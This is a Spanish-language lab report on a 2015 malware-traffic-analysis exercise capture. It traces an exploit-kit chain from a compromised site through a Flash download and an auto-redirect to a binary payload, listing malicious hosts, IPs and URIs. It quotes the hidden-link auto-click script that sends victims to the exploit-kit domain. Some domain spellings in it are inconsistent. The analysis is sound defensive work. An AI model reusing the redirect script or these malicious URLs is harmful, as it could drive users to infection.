## Informe: Análisis de .pcap malicioso  

## Objetivo
Descargar y analizar con Wireshark un .pcap malicioso a modo de ejercicio de `malware-traffic-analysis.net`. Identificar víctima e IPs sospechosas, seguir direcciones hasta los posibles vectores de ataque y descarga de binarios/kits de explotación.
## Captura
- Archivo: `2015-01-09-traffic-analysis-exercise.pcap`
- Título: "Windows user views a website and gets a EK traffic."
- Fecha: 09/01/2015
- Packets: 503
- Length: 450151 bytes
- Elapsed: 00:01:40
- Primer trama: 11:24:40
- Última trama: 11:26:21

## Direcciones y protocolos
- IP víctima: 192.168.204.137
- PTRs: `a4.71.7e4b.ip4.static.sl-reverse.com` [75.126.113.164] | `ip-69.65.9.55.hosted.by.giganet.com` [69.65.9.55]
- Conversaciones:
  - 1. 192.168.204.137 <-> 167.160.46.121 (462 paquetes): servidor de la redirección y el payload final
  - 2. 192.168.204.137 <-> 94.199.178.119 (21 paquetes): sitio de entrada (www.opushangszer.hu)
  - 3. 192.168.204.137 <-> 69.65.9.55 (10 paquetes): akronkappas.com, redirección automática
  - 4. 192.168.204.137 <-> 75.126.113.164 (10 paquetes): imprintchurch.org, descarga del .swf
- Procolos: 
  - Frame, Ethernet, IPv4, TCP 100% (503 paquetes)
  - HTTP 3.4% (17 paquetes)
    - 8 GET, 8 200 OK, 1 POST
- Puertos de origen: 49168, 49186, 49190, 49188

## HTTP
- Consultas DNS (0) | HTTP Request GET (8) | HTTP Response 200 (8) | POST (1)
- 192.168.204.137:49168 -> 94.199.178.119:80
  - GET | No. 4 | Time 0.188623 | User-Agent Mozilla/4.0 | Host: `www.opushangszer.hu` | URI `http://www.opushangszer.hu/` 
  - 200 OK | No. 17 | Time 0.888878 | Server Apache/2.2.12 Ubuntu | Content-Type text/html 
- 192.168.204.137:49186 -> 75.126.113.164:80
  - GET | No. 25 | Time 5.904746 | User Agent Mozilla/4.0 | Host: `imprintchurch.org` | URI `http://imprintchurch.org/d6bc1dc7da4ed54a62b93b5d0f1cc40c.swf`
  - 200 OK | No. 27 | Time 6.237798 | Server nginx | Content-Type application/x-shockwave-flash | Content-Length 942
- 192.168.204.137:49190 -> 167.160.46.121:80 (6 GET 5 200 OK)
  - GET:
    - No. 42 | Time 9.340815 | Host: `static.domainvertythephones.com` | URI `http://static.domainvertythephones.com/3h251q2c35`
    - No. 114 | Time 14.674029 | Host: `static.domainvertythepones.com` | URI `http://static.domainvertythephones.com/xEztiZ7NM12Vj9c2RTB_MT0UEYH_re0UqLWZq_v`
    - No. 382 | Time 31.485705 | Host: `static.domainvertythepones.com` | URI `http://static.domainvertythephones.com/ah9KedcNijtKbdju6QOisUuU1VEEgo9GoKnhBFi`
    - No. 387 | Time 31.977238 | Host: `static.domainvertythepones.com` | URI `http://static.domainvertythephones.com/qxrWmriaPVb2cBLwxw1uR_EEnOuZR9mgVr3ReB3`
    - No. 487 | Time 34.216765 | Host: `static.domainvertythepones.com` | URI `http://static.domainvertythephones.com/RSBbr6XDxZwv-i2lhZFras66SJRIL5vez28iudd`
    - No. 493 | Time 35.257792 | Host: `static.domainvertythepones.com` | URI `http://static.domainvertythephones.com/gSEUozajoHorzUcfwjgep5-0HOV5tn4pzQS8exf`
  - 200 OK:
    - No. 107 | Content-Type text/html
    - No. 379 | Content-Type application/octet-stream
    - No. 484 | Content-Type text/html
    - No. 489 | Content-Type text/html
    - No. 495 | Content-Type text/html
- 192.168.204.137:49188 -> 69.65.9.55:80 
  - POST | No. 33 | Time 6.868301 | Host: `akronkappas.com` | Content-Type: application/x-www-form-urlencoded | Content-Length: 307 | URI `http://akronkappas.com/d2a42e1f7d9a1021bd7d93af414c95c4.php?q=70a9b40eb73da114`
  - 200 OK | No. 35 | Time 8.849525 | Server Apache | Content-Type: text/html  
## Tráfico anómalo
- Cadena de redirección automática sin interacción del usuario; la respuesta del POST a `akronkappas.com` (No. 35) contiene un enlace oculto y un script que ejecuta clic automático: `<a id='myLink' href='http://static.domainvertythepones.com/3h251q2c35'>click</a><script>document.getElementbyId('myLink').click();</script>`. Esto lleva a la víctima a `static.domainvertythephones.com` sin ninguna acción manual.
- Descarga de un archivo Flash (.swf). No. 27, desde `imprintchurch.org`, Content-Type `application/x-shockwave-flash`, 942 bytes. Flash es un vector de explotación común en esa época (2015)
- De las 6 respuestas de 167.160.46.121, la No. 379 tiene Content-Type `application/octet-stream`, en lugar de `text/html`, consistente con la descarga del payload final.
- Consultas DNS: 0. La víctima se conecta directo a IPs y nombres via HTTP, sin resolución DNS previa visible en la captura.
## Conclusión
La captura muestra una cadena compatible con un **exploit kit** (EK). La víctima visita (192.168.204.137) visita `www.opushangszer.hu` (t=0.18s) y poco después descarga un archivo Flash desde `imprintchurch.org` (t=5.9s), un vector de explotación típico de la época.\
A los 6.8s, un POST a `akronkappas.com` devuelve una página con una redirección automática hacia `static.domainvertythephones.com`, dominio con nombre deliberademente parecido a uno legítimo. Entre los 9.3 y los 35.2s, la víctima realiza 6 peticiones a ese dominio, una de las cuales (No. 379) entrega contenido de tipo `application/octet-stream`, consistente con la descarga de un binario.\
El tráfico se concentra en 4 conversaciones TCP, sin ninguna consulta DNS visible en la captura.\
Queda pendiente investigar:
- 1. Comportamiento del objeto `.swf` descargado.
- 2. Nombre y tamaño del binario entregado por `static.domainvertythephones.com`.
- 3. Por qué no hay consultas DNS para ninguno de los 4 hosts.








